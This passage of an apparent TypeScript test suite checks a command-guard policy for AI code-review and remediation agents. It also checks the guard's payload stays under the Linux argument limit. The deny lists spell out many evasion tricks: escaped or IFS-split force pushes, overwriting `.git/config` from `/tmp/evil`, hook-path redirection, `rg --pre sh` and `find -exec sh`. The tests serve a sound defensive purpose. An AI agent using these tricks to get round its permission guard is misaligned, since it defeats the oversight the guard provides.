      'git config remote.origin.mirror true',
      'git -C . config remote.origin.mirror true',
      'git -c remote.origin.push=+HEAD:refs/heads/main push',
      'git -c remote.origin.mirror=true push',
      'git -c\tremote.origin.push=+main push',
      'git -c\t push.default=current push',
      'git -c remote.origin.PUSH=+main push',
      'git -c PUSH.default=current push',
      'git -c user.name=x commit -m "tidy"',
      'git -c remote.origin.mirror push',
      'git    -c remote.origin.mirror push',
      'git\t-c x=y status',
      'echo \'[remote "origin"]\' >> .git/config',
      'sed -i s/a/b/ .git/config',
      "git -c alias.p='push --force' p",
      'git push ""--force',
      'git push ""+main',
      "git push ''--force",
      // A shell expands `$` and a backtick before git sees the command, so the
      // whole policy refuses both characters.
      'git push${IFS}--force',
      'git push${IFS}-f',
      'git push${IFS}--mirror',
      'git push$IFS--force',
      'git push ${IFS}--force',
      'git push `cat /tmp/ref`',
      'git push $(cat /tmp/ref)',
      // The repository's own configuration file, by directory spelling and file
      // name prefix, through a literal path and a glob path.
      'echo "[alias]" >> ~/.gitconfig',
      'echo "p = push --force" >> ~/.gitconfig',
      'cat ~/.gitconfig',
      'cp /tmp/evil .git/confi?',
      'cp /tmp/evil .g?t/config',
      'mv /tmp/evil .git/con?ig',
      // A write aimed at the bare file name, which a `cd` node cannot classify
      // by directory because the CLI never evaluates that node.
      'mv /tmp/evil config',
      'cp /tmp/evil config',
      'sed -i s/a/b/ config',
      'echo "[alias]" >> config',
      'printf x > config',
      'echo "[alias]" >>config',
      'printf x >config',
      'mv /tmp/evil confi?',
      // The same target spelled with a one-character glob or a quoted segment,
      // and the subcommand form of a configuration key in upper case.
      'mv /tmp/evil con?ig',
      'cp /tmp/evil c?nfig',
      'mv /tmp/evil "con"fig',
      "cp /tmp/evil 'con'fig",
      'cp /tmp/evil "config"',
      'mv /tmp/evil \t"config"',
      'mv /tmp/evil\tcon?ig',
      'echo "[alias]" >>\tconfig',
      'printf x >\tconfig',
      "mv /tmp/evil 'config'",
      'sed -i s/a/b/ "config"',
      'git config remote.origin.PUSH +main',
      'git -C . config alias.P "push --force"',
      'git config remote.origin.MIRROR true',
      'git config --global include.path /tmp/inc',
      'git  config remote.origin.mirror true',
      'git   config remote.origin.push +main',
      'git config remote.origin.mIxEd true',
      'git config --add core.x 1',
      'git p\\ush --force',
      'git push --for\\ce',
      'cp /tmp/evil .git/co?fig',
      'mv /tmp/evil .git/co*f',
      'git -c\tremote.origin.mirror push',
      'find .git -name config -exec cp /tmp/evil {} +',
      'find . -execdir mv /tmp/evil config ;',
      // The subcommand word split by a continuation.
      'git pu\\sh --force',
      // The transport commands carry the same options as the push subcommand.
      'git send-pack --force origin main',
      'git send-pack origin +main',
      'git -C . send-pack --mirror origin',
      // A shell hands a line continuation to git inside one command; the
      // matcher normalizes the backslash to a slash, so the push rules reach it.
      'git push \\\n--force',
      'git push \\\n--mirror',
      'git push origin \\\n+main',
      // The branch-creation re-allow takes a `*` before the subcommand, so an
      // inline setting carried behind a global option must still be refused.
      'git -c core.hooksPath=/tmp/evil switch -c x',
      'git -c core.pager=less branch -c a b',
      'git -C . -c core.x=1 switch -c y',
      'git --no-pager -c core.pager=cat log',
      // The separator run after the inline flag may be a tab or a mixed run.
      'git -c\tcore.x=1 switch -c y',
      'git -c\tcore.hooksPath=/tmp/evil branch -c a b',
      'git  -c\tcore.x=1 switch -c y',
      // A word split by two escapes reaches the matcher as two slashes.
      'git p\\u\\sh --force',
      // Every split count of a subcommand word, and the other write tools.
      'git p\\u\\s\\h -f',
      'git p\\u\\s\\h --force',
      'git p\\u\\s\\h origin +main',
      'git c\\o\\n\\f\\i\\g remote.origin.mirror true',
      'sort -o .git//config /tmp/payload',
      'sort -o out.txt src/a.ts',
      'sort src/a.ts -o out.txt',
      'sort --output=out.txt src/a.ts',
      // The option may take its file attached, with a space or a tab.
      'sort -oconfig /tmp/payload',
      'sort -o\tconfig /tmp/payload',
      'sort --output=.git//config /tmp/payload',
      'sort -o .git/./config /tmp/payload',
      'uniq /tmp/payload .git//config',
      'sort -rno config /tmp/payload',
      'sort -rnoconfig /tmp/payload',
      'sort -rno .git////config /tmp/payload',
      'sort --o=out.txt src/a.ts',
      'git p\\u\\sh origin +main',
      'g\\i\\t push --force',
      'git pu\\s\\h -f',
      // A quote joined inside the configuration file name at one boundary.
      'cp /tmp/evil con"fig"',
      'mv /tmp/evil confi"g"',
      "sed -i s/a/b/ c'onfig'",
      'cp /tmp/evil .git/"config"',
      'mv /tmp/evil .git/c"onfig"',
      'echo "[alias] p = push --force" >> .git/"config"',
      'echo "mirror = true" >> "config"',
      'echo "mirror = true" >> ~/.gitcon"fig"',
      // A doubled quote pair inside the name, and an escaped inline flag.
      'cp /tmp/evil con""fig',
      "sed -i s/a/b/ c''onfig",
      'git -\\c remote.origin.mirror=true push',
      // The whole policy refuses both quote characters, so a quote anywhere is
      // refused, including a commit message and a stream edit that carry one.
      "git p'ush' --force",
      'git pu""sh --force',
      'git commit -m "tidy the retry path"',
      'cp "src/a b.ts" dst.ts',
      'git -\\c remote.origin.push=+main push',
      // The directory spelling of the configuration target, with a repeated or
      // a dot separator. The shell resolves both to the same file.
      'echo "[alias]" >> .git//config',
      'cp /tmp/evil .git//config',
      'mv /tmp/evil .git/./config',
      'sed -i s/a/b/ .git//////config /tmp/x',
      'mv /tmp/payload .git/./././config',
      'rg --pre sh src',
      'rg --pre=sh src',
      'rg -n --pre /bin/sh src',
      'rg --pre-glob foo src',
      'rg\t--pre sh src',
      'rg --\\pre sh src',
      'git push {origin,--force} main',
      'git {p..p}ush --force',
      'git {c..c}onfig remote.origin.mirror true',
      'cp /tmp/evil .{g..g}it/{c..c}onfig',
      'find . {-exec,sh,-c,id,+}',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    for (const command of [
      'git push',
      'git push origin main',
      'git push origin HEAD:refs/heads/branch',
      'git push origin main:refs/heads/branch',
      'git push upstream main',
      'git push origin HEAD',
      'git -C . push origin main',
      'git --no-pager push origin main',
      'git push origin feature/fix-the-thing',
      'git push origin a-b',
      'git push origin my-branch-name',
      'git push origin HEAD:refs/heads/a-b',
      'git push origin feature/force-fix',
      'git push origin a+b',
      'git push origin :old',
      // The remediation prompt names these four forms for its own workflow.
      'git add src/app.ts',
      'git commit -F /tmp/commit-message.txt',
      'git push origin security-remediation/npm-ghsa-1234-5678-9abc/1',
      'gh pr create --fill --head security-remediation/npm-ghsa-1234-5678-9abc/1',
      'git status',
      'git diff --stat',
      'git log --oneline -5',
      'git fetch origin main',
      'git config user.email',
      'git -C . config user.email',
      'git switch -c fix/thing',
      'git -C . switch -c fix/thing',
      'git branch -c a b',
      'git -C . branch -c a b',
      'mv src/a.ts src/b.ts',
      'cp src/a.ts src/b.ts',
      'sed -i s/a/b/ src/app.ts',
      'sed -i s/a/b/ docs/git/config.ts',
      'sort src/a.ts',
      // A file name that carries the option letters is not an option.
      'sort changelog-old.txt',
      'sort -u out.txt',
      'sort -k1,1 src/a.ts',
      'sort -t: -k2 data.csv',
      'sort -n -r data.csv',
      'sort -V versions.txt',
      'sort -m a.txt b.txt',
      // A short-option bundle whose arguments end in the option letter is not an
      // output option, and a bundle therefore keeps no deny rule of its own.
      'sort -n foo bar',
      'sort -u /tmp/foo',
      'sort -r repo/hello',
      'sort -rno out.txt src/a.ts',
      'uniq -c src/a.ts',
      'mv src/config.ts src/conf.ts',
      'mv .github/workflows/a.yml .github/workflows/b.yml',
      'cp config.example.json config.test.json',
      'cp src/a.ts dst b.ts',
      'cat .gitignore',
      'cat assets/g/it.png',
      'cat docs/gi/t.md',
      'cat .github/workflows/ci.yml',
      'cat package/config.json',
      'git push origin fix-cache',
      'git checkout -b fix-cache',
      'pnpm test -- package',
      // The whole policy refuses both quote characters, so these carry no quote
      // and show the plain form each accepted cost replaces.
      'sed -i s/^x/y/ src/app.ts',
      'jq .a package.json',
      'git commit -m fix-pre-commit-hook',
      // These pin the behaviour the narrowed rules must keep: a branch name
      // whose dot sits behind the `-c` of the branch-creation form stays
      // allowed, and a quote or a dot inside an ordinary path stays allowed.
      'git -C . switch -c fix/thing',
      'git -C . branch -c a b',
      'git --no-pager switch -c x',
      'git switch -c release/1.2',
      // A branch name that carries a subcommand word keeps its allow.
      'git switch -c switch-fix',
      'git switch -c fix/switch',
      'git branch -c switch a',
      'git -C . switch -c release/1.2',
      'git --no-pager branch -c a b',
      'cp config.example.json config.test.json',
      'mv src/config.ts src/conf.ts',
      'touch src/config.ts',
      'rg -n createSession src',
      'rg --pretty createSession src',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });
});

describe('command guard permission payload budget', () => {
  // Linux `execve` rejects a single argument or environment string longer than
  // MAX_ARG_STRLEN (131,072 bytes) with E2BIG. KILO_CONFIG_CONTENT carries the
  // serialized permission map alongside provider, MCP server, and agent
  // configuration, so the guard's serialized permission map must stay well
  // below that kernel limit to leave headroom for the rest of the config.
  const PERMISSION_BUDGET_BYTES = 96 * 1024;
  const bitbucketReviewId = '123e4567-e89b-12d3-a456-426614174023';

  type GuardCase = {
    name: string;
    policy: CommandGuardPolicy;
    reviewId?: string;
    publisherRules: boolean;
  };

  const github = getCommandGuardPolicy('code-review', 'github', undefined, {
    repo: 'o/r',
    number: 7,
  });
  const gitlab = getCommandGuardPolicy('code-review', 'gitlab');
  const bitbucket = getCommandGuardPolicy('code-review', 'bitbucket', bitbucketReviewId);
  const securityRemediation = getCommandGuardPolicy('security-remediation', 'github');
  const securityAgent = getCommandGuardPolicy('security-agent');
  if (!github || !gitlab || !bitbucket || !securityRemediation || !securityAgent) {
    throw new Error('Expected command guard policies');
  }

  const cases: GuardCase[] = [
    { name: 'code-review github pull request', policy: github, publisherRules: true },
    { name: 'code-review gitlab', policy: gitlab, publisherRules: false },
    {
      name: 'code-review bitbucket',
      policy: bitbucket,
      reviewId: bitbucketReviewId,
      publisherRules: false,
    },
    { name: 'security-remediation github', policy: securityRemediation, publisherRules: false },
    { name: 'security-agent read-only', policy: securityAgent, publisherRules: false },
  ];

  function composedPayload(entry: GuardCase): string {
    const guardPermissions = getCommandGuardPermissions(
      entry.policy,
      '/workspace/app',
      entry.reviewId
    );
    const permission: Record<string, unknown> = {
      ...CONTROL_PLANE_SANDBOX_PERMISSION,
      question: 'deny',
      ...guardPermissions,
    };
    const guardBash = guardPermissions.bash;
    if (entry.publisherRules && typeof guardBash === 'object') {
      permission.bash = { ...guardBash, ...buildGitHubReviewBashRules() };
    }
    return JSON.stringify({ permission });
  }

  it('keeps every policy permission map within the argument budget', () => {
    for (const entry of cases) {
      const payload = composedPayload(entry);
      expect(Buffer.byteLength(payload, 'utf8'), entry.name).toBeLessThanOrEqual(
        PERMISSION_BUDGET_BYTES
      );
    }
  });

  it('passes the composed GitHub permission payload to /bin/sh without E2BIG', () => {
    const entry = cases[0];
    if (!entry) throw new Error('Expected code-review github case');
    const payload = composedPayload(entry);
    expect(Buffer.byteLength(payload, 'utf8')).toBeLessThanOrEqual(PERMISSION_BUDGET_BYTES);
    const result = spawnSync('/bin/sh', ['-c', 'true'], {
      env: { ...process.env, KILO_CONFIG_CONTENT: payload, OPENCODE_CONFIG_CONTENT: payload },
    });
    expect(result.error).toBeUndefined();
    expect(result.status).toBe(0);
  });
});
